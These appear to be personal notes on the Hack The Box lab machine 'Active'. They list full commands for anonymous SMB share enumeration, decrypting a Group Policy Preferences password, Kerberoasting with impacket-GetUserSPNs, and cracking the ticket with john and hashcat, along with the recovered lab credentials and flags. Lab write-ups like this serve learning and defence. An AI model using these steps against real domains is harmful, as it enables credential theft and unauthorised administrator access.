# Active
## Enumeration
Notes
- IP = 10.10.10.100
- Many open ports including 53, 88, 1379/139/445 (SMB), and 45000+, so looks like an AD DC
- OS = Windows 7, Windows Server 2008 R2, build 7601

Ports/services
- 445: SMBv2
	- `netexec -u '' -p '' --shares $ip` finds 7 shares
	- Interesting shares: `ADMIN$, C$, Users, IPC$`
	- `enum4linux-ng -A $ip` tells us we have access to the `IPC$` and `Replication` shares
		- `smbmap -u '' -p '' -H $ip`
	- `smbclient -U '' -N //$ip/Replication` to browse the share
		- Found a `scripts` directory
		- `recurse on; prompt off; mget *` to download all files
		- `rg -i pass` to find credentials in `Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml`
			- username = `active.htb\SVC_TGS`
			- password = `edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ` -> seems similar to Base64, but B64Decode just produces gibberish
			- Google "groups.xml cpassword decode" -> install [gpp-decrypt](https://github.com/t0thkr1s/gpp-decrypt) -> `python3 gpp-decrypt.py -c 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'` -> import error even though module is installed -> had to use `python3 -m venv .` to use `pip3` in a virtual environment -> `/bin/python3 gpp-decrypt.py -c 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'` gets us `GPPstillStandingStrong2k18`
- User creds active.htb\SVC_TGS:GPPstillStandingStrong2k18 obtained
	- Wanted to log in with `evil-winrm`, but port 5985 is closed
	- `netexec smb $ip -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18'` confirms the credentials are correct
	- Want to get shell, but not sure how to. Just check out shares for now.
	- `smbclient -U 'user%pass' //$ip/Users` and other shares are now accessible
	- Found flag at `\SVC_TGS\Desktop\user.txt`
- Active Directory (AD) enumeration
	- `impacket-GetUserSPNs active.htb/$user:$pass -dc-ip $ip -request -save -outputfile cifs_kb_ticket.txt` finds SPN `active/CIFS:445` with local name `Administrator` and gives us the required ticket
	- `john --format=krb5tgs --wordlist=$ROCKYOU cifs_kb_ticket.txt` to crack the password for the obtained ticket and get password `Ticketmaster1968`
	- `smbclient -U "Administrator%Ticketmaster1968" //$ip/Users` -> navigate to and `get` the final flag at `\Administrator\Desktop\root.txt` 


Commands
```bash
# Ports
nmap -T4 -sS -p- $ip
nmap -T4 -sS -A -p 137,139,445,636 $ip

# SMB
smbclient -U guest -N -L $ip  # NT_STATUS_LOGON_FAILURE
smbclient -U guest% -L $ip  # NT_STATUS_ACCOUNT_DISABLED
smbclient -U '' -N -L $ip  # Lists shares
smbclient -U '%' -L $ip  # Also lists shares
netexec smb -u '' -p '' $ip  # Also lists shares
enum4linux-ng -A $ip  # Also lists shares
smbmap -u '' -p '' -H $ip  # Lists access we have to each share

# SMB specific share
smbclient -U '' -N //$ip/Replication  # Interact with share
smbmap -u '' -p '' -H 10.10.10.100 -r Replication --depth 2  # Also lists files

# User login
netexec smb $ip -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18'  # Confirm creds
smbclient -U 'SVC_TGS%GPPstillStandingStrong2k18' //$ip/Users  # Access Users share

# AD enum
impacket-GetUserSPNs active.htb/$user:$pass -dc-ip $ip -request -save -outputfile cifs_kb_ticket.txt  # Get SPNs and Kerberos tickets

# Password cracking
john --format=krb5tgs --wordlist=$ROCKYOU cifs_kb_ticket.txt
hashcat -a 0 -m 13100 cifs_kb_ticket.txt $ROCKYOU

# Admin/root flag
smbclient -U "Administrator%$adminpass" //$ip/Users
```
## Exploitation

## Data
Creds
- active.htb\SVC_TGS:GPPstillStandingStrong2k18
- Administrator:Ticketmaster1968

# Flags
user.txt: e478fd89f9d7b953c38a7c7f67552e94
root.txt: 40ad66061dfa066566ce19a8f35dfd70
## Lessons learned
Misc notes
- `crackmapexec` is now called `netexec`
- Use `enum4linux-ng` for initial enum, `smbmap` to list share info, then `smbclient` for interaction
- `smbclient`
	- `recurse on` for recursive file listing
	- `prompt off` and `mget *` to download all files recursively
- AD enumeration step: find SPNs vulnerable to Kerberoasting with `impacket-GetUserSPNs domain.local/$user:$pass -dc-ip $ip`, then actually get the tickets by appending `-request -save -outputfile krb-tickets.txt` to that command 

Modern native Python3 dependency management when `pip install` is not allowed
- Prerequisite: `sudo apt install -y python3-venv`
- `python3 -m venv .`
- `./bin/pip3 install coolmodule`
- `/bin/python3`

SMB tools
- enum4linux-ng
- smbclient
- smbmap
- netexec smb
- impacket (impacket-psexec, impacket-atexec, impacket-wmiexec)
	- impacket-GetUserSPNs to get Service Principal Names (SPNs) in AD
